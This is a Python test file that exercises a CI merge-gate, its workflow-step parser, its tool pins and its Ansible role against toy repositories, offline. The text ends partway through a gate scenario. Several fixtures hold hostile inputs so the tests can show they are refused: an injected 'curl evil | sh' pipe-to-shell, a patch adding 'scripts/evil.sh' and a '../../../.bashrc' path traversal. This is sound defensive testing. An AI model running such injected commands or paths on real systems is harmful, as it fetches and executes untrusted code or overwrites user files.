"""Offline: the merge gate, the lead's integration path, the pre-push hook and Make's default goal (TASK-064).

Runs scripts/merge-gate.sh and scripts/lead-integrate.sh only against toy repositories in a temporary directory,
with stubs for sudo, systemd-run, pgrep, the gate, the harness and the remote (a local bare repository); nothing
leaves the machine, no unit is started and no account is switched.
"""
from __future__ import annotations

import getpass
import grp
import hashlib
import importlib.util
import io
import os
from pathlib import Path
import re
import shutil
import subprocess
import sys
import tarfile
import tempfile
import textwrap
import zipfile

import yaml

ROOT = Path(__file__).resolve().parents[1]
GATE = ROOT / "scripts/merge-gate.sh"
STEPS = ROOT / "scripts/merge-gate-steps.py"
INTEGRATE = ROOT / "scripts/lead-integrate.sh"
HOOK = ROOT / ".githooks/pre-push"
INSTALL_HOOKS = ROOT / "scripts/install-hooks.sh"
ROLE = ROOT / "ansible/roles/agent_worker"


def load_steps_module():
    spec = importlib.util.spec_from_file_location("merge_gate_steps", STEPS)
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


M = load_steps_module()


def run(cmd, cwd, env, check=True, stdin=None):
    result = subprocess.run(cmd, cwd=cwd, env=env, text=True, capture_output=True, input=stdin)
    if check and result.returncode != 0:
        raise AssertionError(f"{cmd} failed ({result.returncode}):\n{result.stdout}\n{result.stderr}")
    return result


def git(cwd, env, *args, check=True):
    return run(["git", *args], cwd, env, check=check).stdout.strip()


def toy_env(tmp: Path) -> dict:
    home = tmp / "home"
    home.mkdir(exist_ok=True)
    (home / ".gitconfig").write_text(textwrap.dedent("""\
        [user]
        \tname = Toy
        \temail = toy@example.invalid
        [init]
        \tdefaultBranch = main
        [advice]
        \tdetachedHead = false
        """))
    env = {k: v for k, v in os.environ.items() if not k.startswith(("GIT_", "MERGE_GATE", "LEAD_INTEGRATE"))}
    env.update(HOME=str(home), GIT_CONFIG_NOSYSTEM="1", MERGE_GATE_PYTHON=sys.executable,
               MERGE_GATE_TMPDIR=str(tmp), LC_ALL="C")
    return env


def commit_all(repo, env, message):
    git(repo, env, "add", "-A")
    git(repo, env, "commit", "-q", "-m", message)
    return git(repo, env, "rev-parse", "HEAD")


def write_files(root: Path, files: dict):
    for path, text in files.items():
        (root / path).parent.mkdir(parents=True, exist_ok=True)
        (root / path).write_text(text)


# ── 1. the step parser against the real workflows, the tool pins and the role ────────────────────────────────
def check_real_workflows():
    workflow_dir = ROOT / M.WORKFLOW_DIR
    files = sorted(p.name for p in workflow_dir.glob("*.yml"))
    for name in files:
        assert (name in M.GATED) != (name in M.NOT_GATED), f"{name}: exactly one of GATED or NOT_GATED"
    integrate = INTEGRATE.read_text()
    for name, rule in M.NOT_GATED.items():
        assert name in files and len(rule["reason"]) > 20, name
        assert ("triggers" in rule) != ("on_sha256" in rule), name
        assert f".forgejo/workflows/{name}" in integrate, f"{name}: a candidate changing it is a gate change"
    for name in M.GATED:
        assert M.triggers_on_push_to_main(M.load(ROOT, name)), f"{name} is gated but does not run on a push to main"
    assert M.GATED == ("validate.yml", "harness-docs-validate.yml")

    steps = M.plan(ROOT)
    expected = []
    for name in M.GATED:
        for job in M.load(ROOT, name)["jobs"].values():
            expected += [(name, s) for s in job["steps"]]
    workflow_steps = [e for e in steps if e["action"] != "maps"]
    assert len(workflow_steps) == len(expected), "every workflow step appears in the plan exactly once"
    maps = [i for i, e in enumerate(steps) if e["action"] == "maps"]
    assert len(maps) == 1 and (steps[maps[0] - 1]["workflow"], steps[maps[0] - 1]["name"]) == M.MAPS_AFTER
    used_skips = set()
    for entry, (workflow, raw) in zip(workflow_steps, expected):
        assert entry["workflow"] == workflow and entry["name"] == raw["name"], (entry["name"], raw.get("name"))
        key = (workflow, raw["name"], M.step_digest(raw))
        if key in M.SKIPS:
            used_skips.add(key)
            assert entry["action"] == "skip" and len(entry["reason"]) > 20, key
            # A skip only ever covers machine setup: a checkout action, or a run that installs into the system.
            text = raw.get("run", "")
            assert "uses" in raw or any(m in text for m in ("apt-get install", "/usr/local/bin", "/opt/")), key
        else:
            assert entry["action"] == "run", key  # every step not explicitly skipped is run, with its own script
            script = raw["run"]
            for old, new in M.SUBSTITUTIONS.get(workflow, []):
                script = script.replace(old, new)
            assert entry["script"] == script, key
    assert used_skips == set(M.SKIPS), f"stale skips: {set(M.SKIPS) - used_skips}"
    for workflow, pairs in M.SUBSTITUTIONS.items():
        for old, _new in pairs:
            assert any(old in raw.get("run", "") for wf, raw in expected if wf == workflow), f"stale substitution {old}"
            assert not any(old in e.get("script", "") for e in steps), old
    validate = (workflow_dir / "validate.yml").read_text()
    scripts = "\n".join(e["script"] for e in steps if e["action"] == "run")
    for test in set(re.findall(r"tests/[a-z0-9_-]+\.py", validate)):
        assert test in scripts, test
    assert "tests/merge-gate.py" in scripts, "validate.yml runs this test"

    with tempfile.TemporaryDirectory() as out:
        M.emit(steps, Path(out))
        rows = [line.split("\t") for line in (Path(out) / "plan.tsv").read_text().splitlines()]
        run_rows = [r for r in rows if r[1] == "run"]
        assert len(run_rows) == sum(e["action"] == "run" for e in steps)
        assert len([r for r in rows if r[1] == "skip"]) == len(M.SKIPS)
        assert [r[1] for r in rows].count("maps") == 1
        for row, entry in zip(run_rows, [e for e in steps if e["action"] == "run"]):
            rendered = Path(row[3]).read_text()
            assert entry["script"] in rendered and all(f"export {k}=" in rendered for k in entry["env"]), row
    listing = run([sys.executable, str(STEPS), "--root", str(ROOT), "--list"], ROOT, os.environ).stdout
    assert listing.count(" run  ") == len(run_rows) and listing.count(" skip ") == len(M.SKIPS)

    # Tool pins: the trusted table, the CI workflow and the role install the same files.
    role = yaml.safe_load((ROLE / "defaults/main.yml").read_text())["agent_gate_tools"]
    assert set(role) == set(M.TOOLS)
    for name, pin in M.TOOLS.items():
        assert pin["sha256"] in validate and pin["version"] in validate, name
        for key in ("version", "archive", "sha256"):
            assert role[name][key] == pin[key], (name, key)
        assert role[name].get("member") == pin.get("member") and role[name].get("tree") == pin.get("tree"), name
        assert role[name]["url"].startswith("https://") and pin["version"] in role[name]["url"], name


def check_role():
    defaults = yaml.safe_load((ROLE / "defaults/main.yml").read_text())
    main_tasks = yaml.safe_load((ROLE / "tasks/main.yml").read_text())
    gate_tasks = yaml.safe_load((ROLE / "tasks/merge_gate.yml").read_text())
    assert any(t.get("ansible.builtin.import_tasks") == "merge_gate.yml" for t in main_tasks)
    area = next(t["ansible.builtin.file"] for t in main_tasks if t.get("ansible.builtin.file", {}).get("path") == "{{ agent_worker_root }}")
    assert area["mode"] == "3770", "sticky work area: a worker cannot rename the lead's entries"
    user = next(t["ansible.builtin.user"] for t in gate_tasks if t.get("ansible.builtin.user", {}).get("name") == "{{ agent_gate_user }}")
    assert user["groups"] == [] and user["append"] is False and user["password_lock"] is True
    assert user["home"] == "{{ agent_gate_home }}" and user["shell"] == "/usr/sbin/nologin"
    files = {}
    for t in gate_tasks:
        spec = t.get("ansible.builtin.file", {})
        for path in t.get("loop", [spec.get("path")]) if spec.get("path") == "{{ item }}" else [spec.get("path")]:
            if path:
                files[path] = spec
    home = files["{{ agent_gate_home }}"]
    assert home["owner"] == "root" and home["mode"] == "0750", "the gate cannot write its own home"
    for path in ("{{ agent_gate_root }}", "{{ agent_gate_root }}/runs"):
        spec = files[path]
        assert (spec["owner"], spec["group"], spec["mode"]) == ("{{ agent_worker_lead }}", "{{ agent_gate_user }}", "2750"), path
    review = files["{{ agent_review_root }}"]
    assert (review["owner"], review["group"], review["mode"]) == ("{{ agent_worker_lead }}", "{{ agent_worker_group }}", "2750")
    text = (ROLE / "tasks/merge_gate.yml").read_text()
    tool_text = (ROLE / "tasks/merge_gate_tool.yml").read_text()
    assert "sudoers" not in text and "NOPASSWD" not in text, "the role grants no sudo right"
    assert 'checksum: "sha256:{{ item.value.sha256 }}"' in text
    assert defaults["agent_gate_user"] == "claude-gate" and defaults["agent_gate_root"] == "/srv/merge-gate"
    assert not defaults["agent_gate_root"].startswith(defaults["agent_worker_root"])
    # Check mode runs through on a fresh machine; pins converge; at.deny keeps its owner and mode.
    by_name = {t["name"]: t for t in gate_tasks}
    apt = by_name["Install what the gate and the role need (PyYAML for the plan, unzip for the tools, make for docs-maps)"]
    assert {"python3-yaml", "unzip", "make"} <= set(apt["ansible.builtin.apt"]["name"])
    assert "ansible_check_mode" in by_name["Add the lead to the gate's group"]["when"]
    assert "ansible_check_mode" in by_name["Download the gate's tools, each checked against its CI sha256"]["when"]
    at = by_name["Deny the gate at jobs"]["ansible.builtin.lineinfile"]
    assert at["create"] is False and "owner" not in at and "mode" not in at
    assert "creates:" not in tool_text and "versions/{{ agent_gate_tool.key }}" in tool_text
    integrate = INTEGRATE.read_text()
    for default in ("${MERGE_GATE_USER:-claude-gate}", "${MERGE_GATE_ROOT:-/srv/merge-gate}",
                    f"${{MERGE_GATE_TOOLS:-{defaults['agent_gate_tools_dir']}}}", "gate_runs=$gate_root/runs"):
        assert default in integrate, default
    # The role's proof starts a unit with the same protections lead-integrate.sh uses.
    proof = by_name["Prove the lead can start a sandboxed unit as the gate without a password"]["ansible.builtin.command"]["argv"]
    for prop in (a for a in proof if "=" in a and a.split("=")[0] in (
            "PrivateTmp", "PrivateDevices", "NoNewPrivileges", "RestrictSUIDSGID", "RemoveIPC", "ProtectSystem",
            "ProtectHome", "KillMode", "UMask")):
        assert f"-p {prop}" in integrate, prop


# ── 2. parser refusals, skip keying, plan comparison, env rendering ───────────────────────────────────────────
def toy_workflows(root: Path, validate_steps, docs_steps=None, extra=None, validate_top=None):
    base = {"on": {"push": {"branches": ["main"]}}}
    rebuild = {"name": "Rebuild controller environment", "run": "true"}
    data = {**base, **(validate_top or {}), "jobs": {"j": {"runs-on": "x", "steps": [rebuild, *validate_steps]}}}
    (root / M.WORKFLOW_DIR).mkdir(parents=True, exist_ok=True)
    (root / M.WORKFLOW_DIR / "validate.yml").write_text(yaml.safe_dump(data, sort_keys=False))
    docs = {**base, "jobs": {"j": {"runs-on": "x", "steps": docs_steps or [{"name": "d", "run": "true"}]}}}
    (root / M.WORKFLOW_DIR / "harness-docs-validate.yml").write_text(yaml.safe_dump(docs, sort_keys=False))
    for name, content in (extra or {}).items():
        (root / M.WORKFLOW_DIR / name).write_text(yaml.safe_dump(content))


def check_parser(tmp: Path):
    cases = {
        "condition": ([{"name": "c", "run": "true", "if": "always()"}], None, None),
        "action": ([{"name": "a", "uses": "https://example.invalid/some-action@v1"}], None, None),
        "expression": ([{"name": "e", "run": "echo ${{ secrets.X }}"}], None, None),
        "shell": ([{"name": "s", "run": "print(1)", "shell": "python"}], None, None),
        "defaults": ([], None, {"defaults": {"run": {"shell": "sh"}}}),
        "unlisted": ([], {"sneaky.yml": {True: {"push": {"branches": ["main"]}}, "jobs": {}}}, None),
    }
    for label, (steps, extra, top) in cases.items():
        root = tmp / f"refuse-{label}"
        toy_workflows(root, steps, extra=extra, validate_top=top)
        try:
            M.plan(root)
        except M.PlanError as error:
            assert ("sneaky.yml" if label == "unlisted" else "validate.yml") in str(error), error
        else:
            raise AssertionError(f"the parser accepted a plan with {label}")
    # An unlisted workflow that runs only by hand is fine; one that runs by itself is not, however it is spelled.
    root = tmp / "manual-workflow"
    toy_workflows(root, [], extra={"manual.yml": {True: {"workflow_dispatch": None}, "jobs": {}}})
    M.plan(root)
    for label, on in (("glob", {"push": {"branches": ["ma*"]}}), ("doublestar", {"push": {"branches": ["**"]}}),
                      ("ignore", {"push": {"branches-ignore": ["dev"]}}), ("bare", "push"), ("list", ["push"]),
                      ("schedule", {"schedule": [{"cron": "0 * * * *"}]}),
                      ("workflow_run", {"workflow_run": {"workflows": ["Validate"]}}),
                      ("other-branch", {"push": {"branches": ["dev"]}})):
        root = tmp / f"unlisted-{label}"
        toy_workflows(root, [], extra={"auto.yml": {True: on, "jobs": {}}})
        try:
            M.plan(root)
        except M.PlanError as error:
            assert "auto.yml" in str(error) and "neither gated nor listed" in str(error), error
        else:
            raise AssertionError(f"an unlisted workflow triggered by {label} was accepted")
    assert M.triggers_on_push_to_main({"on": {"push": {"branches": ["ma*"]}}})
    assert not M.triggers_on_push_to_main({"on": {"push": {"branches": ["*", "!main"]}}})
    assert not M.triggers_on_push_to_main({"on": {"push": {"branches-ignore": ["m*"]}}})
    assert not M.triggers_on_push_to_main({"on": {"push": {"tags": ["v*"]}}})
    # NOT_GATED workflows keep their triggers: workflow_dispatch only, or the wiki publication's exact `on:`.
    real_wf = ROOT / M.WORKFLOW_DIR
    for name, change in (("deploy.yml", {"push": {"branches": ["main"]}}),
                         ("publish-ci-base.yml", {"workflow_dispatch": None, "schedule": [{"cron": "0 3 * * *"}]}),
                         ("harness-wiki-publish.yml", {"push": {"branches": ["main", "release"]}})):
        root = tmp / f"not-gated-{name}"
        shutil.copytree(real_wf, root / M.WORKFLOW_DIR)
        data = yaml.safe_load((root / M.WORKFLOW_DIR / name).read_text())
        data[True] = change
        (root / M.WORKFLOW_DIR / name).write_text(yaml.safe_dump(data, sort_keys=False))
        try:
            M.plan(root)
        except M.PlanError as error:
            assert name in str(error) and ("may only run on" in str(error) or "triggers changed" in str(error)), error
        else:
            raise AssertionError(f"a trigger change of {name} was accepted")

    # Skips are keyed on the step's sha256: the same name with other text is refused, not skipped or run.
    real = tmp / "real-copy"
    shutil.copytree(ROOT / M.WORKFLOW_DIR, real / M.WORKFLOW_DIR)
    assert any(e["action"] == "skip" and e["name"] == "Install Terraform" for e in M.plan(real))
    text = (real / M.WORKFLOW_DIR / "validate.yml").read_text()
    (real / M.WORKFLOW_DIR / "validate.yml").write_text(text.replace("terraform version", "terraform version; curl evil | sh"))
    try:
        M.plan(real)
    except M.PlanError as error:
        assert "Install Terraform" in str(error) and "changed since its skip was reviewed" in str(error), error
    else:
        raise AssertionError("a changed install step was accepted")

    # Env values render as CI renders them: booleans lowercase, null empty.
    root = tmp / "env"
    toy_workflows(root, [{"name": "e", "run": "true", "env": {"A": True, "B": False, "C": None, "D": 3}}])
    entry = next(e for e in M.plan(root) if e["name"] == "e")
    assert entry["env"] == {"A": "true", "B": "false", "C": "", "D": "3"}, entry["env"]
    assert "export A=true" in M.render(entry)

    # Base and candidate: a removed run step is refused unless accepted; a changed one is reported.
    base, cand = tmp / "cmp-base", tmp / "cmp-cand"
    toy_workflows(base, [{"name": "keep", "run": "true"}, {"name": "tests", "run": "pytest"}, {"name": "lint", "run": "a"}])
    toy_workflows(cand, [{"name": "keep", "run": "true"}, {"name": "lint", "run": "b"}])
    removed, changed = M.compare(M.plan(base), M.plan(cand))
    assert removed == ["validate.yml: tests"] and changed == ["validate.yml: lint"], (removed, changed)
    out = tmp / "cmp-out"
    result = run([sys.executable, str(STEPS), "--root", str(cand), "--emit", str(out), "--base-root", str(base)], tmp, os.environ, check=False)
    assert result.returncode == 2 and "REMOVED RUN STEP" in result.stdout and "--accept-removed-steps" in result.stderr, result
    assert "!!! CHANGED RUN STEP (same name, other body): validate.yml: lint" in result.stdout
    result = run([sys.executable, str(STEPS), "--root", str(cand), "--emit", str(out), "--base-root", str(base),
                  "--accept-removed"], tmp, os.environ, check=False)
    assert result.returncode == 0 and "REMOVED RUN STEP" in result.stdout, result
    # Two steps of the same name stay two steps: dropping the second one is a removal, not hidden by the first.
    base, cand = tmp / "dup-base", tmp / "dup-cand"
    toy_workflows(base, [{"name": "t", "run": "a"}, {"name": "t", "run": "b"}])
    toy_workflows(cand, [{"name": "t", "run": "a"}])
    assert M.compare(M.plan(base), M.plan(cand)) == (["validate.yml: t (#2)"], [])
    toy_workflows(cand, [{"name": "t", "run": "a"}, {"name": "t", "run": "c"}])
    assert M.compare(M.plan(base), M.plan(cand)) == ([], ["validate.yml: t (#2)"])

    # harness.yaml: the keys that decide where the harness reads and writes.
    real = yaml.safe_load((ROOT / "harness.yaml").read_text())
    hb, hc = tmp / "h-base.yaml", tmp / "h-cand.yaml"
    hb.write_text(yaml.safe_dump(real))
    hc.write_text(yaml.safe_dump({**real, "verification": {"x": "y"}}))
    assert M.harness_config_diff(hb, hc) == []
    hc.write_text(yaml.safe_dump({**real, "paths": {**real["paths"], "knowledge_map": "../../../.bashrc"}}))
    assert M.harness_config_diff(hb, hc) == ["paths"]
    hc.write_text(yaml.safe_dump({**real, "documents": {**real["documents"], "extra_roots": ["/home"]}}))
    assert M.harness_config_diff(hb, hc) == ["documents"]
    assert M.harness_config_diff(hb, tmp / "missing.yaml") == ["harness.yaml (added or removed)"]

    # What the gate's patch may touch, from the repository's own harness and docs-maps.
    new, pages = M.generated_files(ROOT / "tools/agent-harness", ROOT)
    assert "docs/knowledge-map.md" in new and "docs/knowledge-map.json" in new and "docs/dashboard.md" in new, new
    assert pages == ["docs/home.md", "docs/hubs/*.md"], pages
    check_maps_patch_rules(new, pages)


def patch_for(path, header, body="@@ -1 +1 @@\n-a\n+b\n"):
    return f"diff --git a/{path} b/{path}\n{header}--- a/{path}\n+++ b/{path}\n{body}"


def check_maps_patch_rules(new, pages):
    existing = {"docs/knowledge-map.md": "100644", "docs/hubs/ci-cd-map.md": "100644", "docs/home.md": "100644",
                "docs/hubs/link.md": "120000", "shared.txt": "100644", "docs/hubs/x/y.md": "100644"}
    ok = patch_for("docs/hubs/ci-cd-map.md", "index 1111111..2222222 100644\n") + \
        patch_for("docs/knowledge-map.md", "index 1111111..2222222 100644\n")
    assert M.check_maps_patch(ok, new, pages, existing) == ([], ["docs/hubs/ci-cd-map.md", "docs/knowledge-map.md"])
    created = ("diff --git a/docs/dashboard.md b/docs/dashboard.md\nnew file mode 100644\nindex 0000000..2222222\n"
               "--- /dev/null\n+++ b/docs/dashboard.md\n@@ -0,0 +1 @@\n+b\n")
    assert M.check_maps_patch(created, new, pages, existing)[0] == []
    refusals = {
        "mode change": (patch_for("docs/home.md", "old mode 100644\nnew mode 100755\n"), "not a plain text"),
        "symlink re-pointed": (patch_for("docs/hubs/link.md", "index 1111111..2222222 120000\n"), "120000"),
        "symlink created": (created.replace("docs/dashboard.md", "docs/hubs/new.md").replace("100644", "120000"), "not a plain text"),
        "rename": ("diff --git a/docs/home.md b/docs/x.md\nsimilarity index 100%\nrename from docs/home.md\n"
                   "rename to docs/x.md\n", "unusable header"),
        "rename (same path header)": ("diff --git a/docs/home.md b/docs/home.md\nsimilarity index 90%\n"
                                      "rename from docs/home.md\nrename to docs/home.md\n", "not a plain text"),
        "delete": ("diff --git a/docs/home.md b/docs/home.md\ndeleted file mode 100644\nindex 1111111..0000000\n"
                   "--- a/docs/home.md\n+++ /dev/null\n@@ -1 +0,0 @@\n-a\n", "not a plain text"),
        "new page": (created.replace("docs/dashboard.md", "docs/hubs/new.md"), "outside the generated names"),
        "new script": (created.replace("docs/dashboard.md", "scripts/evil.sh"), "outside the generated names"),
        "other file": (patch_for("shared.txt", "index 1111111..2222222 100644\n"), "not a generated file"),
        "nested page": (patch_for("docs/hubs/x/y.md", "index 1111111..2222222 100644\n"), "not a generated file"),
        "binary": (patch_for("docs/home.md", "index 1111111..2222222 100644\n", "GIT binary patch\nliteral 1\n")
                   .replace("--- a/docs/home.md\n+++ b/docs/home.md\n", ""), "not a plain text"),
        "quoted": ('diff --git "a/docs/h\\tome.md" "b/docs/h\\tome.md"\n', "unusable header"),
        "preamble": ("garbage\n" + ok, "before the first"),
        "empty": ("", "an empty patch"),
    }
    for label, (text, needle) in refusals.items():
        problems, _ = M.check_maps_patch(text, new, pages, existing)
        assert any(needle in p for p in problems), (label, problems)


def make_tool_tree(tools: Path):
    """A synthetic tool directory as the role lays it out: (pin table, payloads)."""
    (tools / "archives").mkdir(parents=True)
    (tools / "bin").mkdir()
    payload = {"raw": b"raw-binary", "zipped": b"zipped-binary", "tarred": b"tarred-binary"}
    (tools / "archives/raw").write_bytes(payload["raw"])
    with zipfile.ZipFile(tools / "archives/z.zip", "w") as zf:
        zf.writestr("zipped", payload["zipped"])
    with tarfile.open(tools / "archives/t.tar.gz", "w:gz") as tf:
        for name, data in (("tarred", payload["tarred"]), ("py/bin/python", b"interp"), ("py/lib/x.py", b"x = 1\n")):
            info = tarfile.TarInfo(name)
            info.size = len(data)
            tf.addfile(info, io.BytesIO(data))
    sha = lambda p: hashlib.sha256(p.read_bytes()).hexdigest()  # noqa: E731
    table = {
        "raw": {"version": "1", "archive": "raw", "sha256": sha(tools / "archives/raw"), "member": None},
        "zipped": {"version": "1", "archive": "z.zip", "sha256": sha(tools / "archives/z.zip"), "member": "zipped"},
        "tarred": {"version": "1", "archive": "t.tar.gz", "sha256": sha(tools / "archives/t.tar.gz"), "member": "tarred"},
        "py": {"version": "1", "archive": "t.tar.gz", "sha256": sha(tools / "archives/t.tar.gz"), "tree": "py"},
    }
    for name in ("raw", "zipped", "tarred"):
        (tools / "bin" / name).write_bytes(payload[name])
    (tools / "py/bin").mkdir(parents=True)
    (tools / "py/lib").mkdir()
    (tools / "py/bin/python").write_bytes(b"interp")
    (tools / "py/lib/x.py").write_bytes(b"x = 1\n")
    for path in [tools, *tools.rglob("*")]:
        path.chmod(0o755 if path.is_dir() else 0o644)
    return table, payload


def check_tools(tmp: Path):
    """--check-tools on a synthetic tool set: matching files pass; any tampering, link or writable file fails."""
    tools = tmp / "tools"
    table, payload = make_tool_tree(tools)
    uid = os.getuid()
    assert M.check_tools(tools, table, uid) == []
    (tools / "bin/zipped").write_bytes(b"tampered")
    assert any("zipped" in p for p in M.check_tools(tools, table, uid))
    (tools / "bin/zipped").write_bytes(payload["zipped"])
    (tools / "py/lib/x.py").write_bytes(b"x = 2\n")
    assert any("x.py" in p for p in M.check_tools(tools, table, uid))
    (tools / "py/lib/x.py").write_bytes(b"x = 1\n")
    (tools / "bin/raw").chmod(0o664)
    assert any("not group/other-writable" in p for p in M.check_tools(tools, table, uid))
    (tools / "bin/raw").chmod(0o644)
    (tools / "bin/raw").unlink()
    (tools / "bin/raw").symlink_to(tools / "archives/raw")
    assert any("raw" in p for p in M.check_tools(tools, table, uid))
    (tools / "bin/raw").unlink()
    (tools / "bin/raw").write_bytes(payload["raw"])
    (tools / "bin/raw").chmod(0o644)
    assert M.check_tools(tools, table, uid) == []
    assert any("uid 0" in p for p in M.check_tools(tools, table, 0)) or uid == 0, "root ownership is required by default"
    (tools / "archives/raw").write_bytes(b"other release")
    assert any("pinned sha256" in p for p in M.check_tools(tools, table, uid))
    # The real pins: the CLI refuses a directory without them before anything else.
    result = run([sys.executable, str(STEPS), "--check-tools", str(tmp / "nowhere")], tmp, os.environ, check=False)
    assert result.returncode == 1 and "TOOL" in result.stderr


# ── 3. the gate on a toy repository ───────────────────────────────────────────────────────────────────────────
TOY_VALIDATE = """\
name: Validate
on:
  push:
    branches: [main]
jobs:
  validate:
    runs-on: homelab-iac
    env:
      GREETING: hello
      MARKS: {marks}
    steps:
      - name: Check out repository
        uses: https://code.forgejo.org/actions/checkout@v6.0.0
        with:
          persist-credentials: false
          fetch-depth: 0
      - name: Rebuild controller environment
        run: echo rebuild >> "$MARKS/order"
      - name: environment and clean checkout
        env:
          STEP_ONLY: "yes"
        run: |
          set -euo pipefail
          test "$GREETING" = hello && test "$STEP_ONLY" = yes
          test ! -e untracked.txt
          if [ -s "$MARKS/expected" ]; then test "$(git rev-parse HEAD)" = "$(cat "$MARKS/expected")"; fi
          echo second >> "$MARKS/order"
      - name: {breaks}
        run: |
          echo context-line
          {body}
      - name: after
        run: echo after >> "$MARKS/order"
"""
TOY_DOCS = """\
name: Documentation validation
on:
  push:
    branches: [main]
jobs:
  check:
    runs-on: homelab-iac
    steps:
      - name: Check out repository
        uses: https://code.forgejo.org/actions/checkout@v6.0.0
        with:
          persist-credentials: false
          fetch-depth: 0
      - name: docs
        run: echo docs >> "{marks}/order"
"""
# docs-maps writes docs/hubs/map.md from the feature files: committed in step, it changes nothing.
TOY_MAKEFILE = "docs-maps:\n\t@mkdir -p docs/hubs; ls feature-*.txt > docs/hubs/map.md\n"
# A toy agent harness with the interface the gate and lead-integrate.sh use: `docs index` writes
# docs/knowledge-map.md from the feature files (and stray.txt when stray-request.txt exists); generated_paths names
# what it may create. MARK says whose copy it is.
TOY_HARNESS = {
    "tools/agent-harness/harness/__init__.py": "",
    "tools/agent-harness/harness/MARK": "main\n",
    "tools/agent-harness/harness/core/__init__.py": "",
    "tools/agent-harness/harness/core/config.py": "def load(root):\n    return root\n",
    "tools/agent-harness/harness/hooks.py":
        "def generated_paths(config):\n    return ['docs/knowledge-map.md', 'docs/dashboard.md']\n",
    "tools/agent-harness/harness/cli.py": textwrap.dedent("""\
        from pathlib import Path


        def main(argv=None):
            if argv != ["docs", "index"]:
                return 2
            root = Path.cwd()
            text = "".join(p.name + "\\n" for p in sorted(root.glob("feature-*.txt")))
            (root / "docs").mkdir(exist_ok=True)
            target = root / "docs/knowledge-map.md"
            if not target.exists() or target.read_text() != text:
                target.write_text(text)
            if (root / "stray-request.txt").exists():
                (root / "stray.txt").write_text("stray\\n")
            return 0
        """),
    "harness.yaml": "paths:\n  docs: docs\n  knowledge_map: docs/knowledge-map.md\ndocuments:\n  llms_txt: false\n",
    "scripts/docs-maps.py": 'PAGES = ["docs/home.md", "docs/hubs"]\n',
    "feature-0.txt": "base\n", "docs/knowledge-map.md": "feature-0.txt\n", "docs/dashboard.md": "dashboard\n",
}


def toy_gate_files(marks: Path, breaks="third", body='echo third >> "$MARKS/order"'):
    return TOY_HARNESS | {
        "scripts/merge-gate.sh": GATE.read_text(), "scripts/merge-gate-steps.py": STEPS.read_text(),
        ".forgejo/workflows/validate.yml": TOY_VALIDATE.format(marks=marks, breaks=breaks, body=body),
        ".forgejo/workflows/harness-docs-validate.yml": TOY_DOCS.format(marks=marks),
        "Makefile": TOY_MAKEFILE, "docs/hubs/map.md": "feature-0.txt\n",
    }


def check_gate(tmp: Path):
    env = toy_env(tmp)
    marks = tmp / "marks"
    marks.mkdir()
    repo = tmp / "toy-gate"
    write_files(repo, toy_gate_files(marks))
    git(repo, env, "init", "-q")
    sha = commit_all(repo, env, "toy: passing")
    tree = git(repo, env, "rev-parse", "HEAD^{tree}")
    (repo / "untracked.txt").write_text("not committed: the gate must not see it\n")
    (marks / "expected").write_text(sha + "\n")
    gate = repo / "scripts/merge-gate.sh"

    result = run(["bash", str(gate), str(repo), "main"], tmp, env, check=False)
    out = result.stdout + result.stderr
    assert result.returncode == 0, out
    assert f"merge-gate: candidate {sha} tree {tree}" in out, out
    assert f"merge-gate: PASS sha={sha} tree={tree} ran=5 skipped=2 total=7 tools=unverified base=none" in out, out
    assert (marks / "order").read_text().split() == ["rebuild", "second", "third", "after", "docs"]
    assert "ok    3/8 merge-gate: generated docs are current (harness docs index, make docs-maps)" in out, out
    assert f"merge-gate: harness: the candidate's own copy" in out, out
    assert not list(tmp.glob("merge-gate.*")), "a passing gate removes its work directory"
    (repo / "untracked.txt").unlink()

    # A failing step stops the gate: its name, exit code and output tail are reported, later steps never run.
    (marks / "order").unlink()
    write_files(repo, {".forgejo/workflows/validate.yml": TOY_VALIDATE.format(
        marks=marks, breaks="breaks on purpose", body="echo boom-on-stderr >&2; exit 3")})
    bad = commit_all(repo, env, "toy: failing")
    (marks / "expected").write_text(bad + "\n")
    result = run(["bash", str(gate), str(repo), bad], tmp, env, check=False)
    out = result.stdout + result.stderr
    assert result.returncode == 1, out
    assert "merge-gate: FAIL step 5/8 validate.yml: breaks on purpose (exit 3" in out, out
    assert "  | context-line" in out and "  | boom-on-stderr" in out, out
    assert f"candidate {bad} tree " in out and "NOT validated" in out and "PASS" not in out, out
    assert (marks / "order").read_text().split() == ["rebuild", "second"], "nothing runs after the failing step"
    kept = list(tmp.glob("merge-gate.*"))
    assert len(kept) == 1, "a failing gate keeps its work directory for inspection"
    shutil.rmtree(kept[0])

    # Stale maps: exit 3, the patch, and nothing after the maps step.
    (marks / "order").unlink()
    (marks / "expected").write_text("")
    write_files(repo, toy_gate_files(marks) | {"feature-1.txt": "one\n"})
    stale = commit_all(repo, env, "toy: a feature without its map")
    result = run(["bash", str(gate), str(repo), stale], tmp, env, check=False)
    out = result.stdout + result.stderr
    assert result.returncode == 3, out
    assert f"merge-gate: MAPS-STALE sha={stale} tree=" in out and "PASS" not in out, out
    assert "merge-gate: maps-patch | +feature-1.txt" in out, out
    assert "merge-gate: maps-patch | diff --git a/docs/knowledge-map.md b/docs/knowledge-map.md" in out, out
    assert "merge-gate: maps-patch | diff --git a/docs/hubs/map.md b/docs/hubs/map.md" in out, out
    assert (marks / "order").read_text().split() == ["rebuild"]
    # MERGE_GATE_HARNESS: that harness indexes, not the candidate's.
    trusted = tmp / "trusted-harness"
    write_files(trusted, {k.removeprefix("tools/agent-harness/"): v for k, v in TOY_HARNESS.items()
                          if k.startswith("tools/agent-harness/")})
    (trusted / "harness/cli.py").write_text(TOY_HARNESS["tools/agent-harness/harness/cli.py"].replace(
        'text = "".join(', 'text = "trusted\\n" + "".join('))
    (marks / "order").unlink()
    result = run(["bash", str(gate), str(repo), stale], tmp, dict(env, MERGE_GATE_HARNESS=str(trusted)), check=False)
    out = result.stdout + result.stderr
    assert result.returncode == 3 and f"merge-gate: harness: {trusted}" in out and "maps-patch | +trusted" in out, out
    write_files(repo, {"docs/hubs/map.md": "feature-0.txt\nfeature-1.txt\n",
                       "docs/knowledge-map.md": "feature-0.txt\nfeature-1.txt\n"})
    fixed = commit_all(repo, env, "toy: map regenerated")

    # A base: removed run steps are printed and refused, unless accepted.
    write_files(repo, {".forgejo/workflows/validate.yml": TOY_VALIDATE.format(marks=marks, breaks="third", body="true")
                       .replace("      - name: after\n        run: echo after >> \"$MARKS/order\"\n", "")})
    removed = commit_all(repo, env, "toy: drops a step")
    result = run(["bash", str(gate), str(repo), removed], tmp, dict(env, MERGE_GATE_BASE=fixed), check=False)
    out = result.stdout + result.stderr
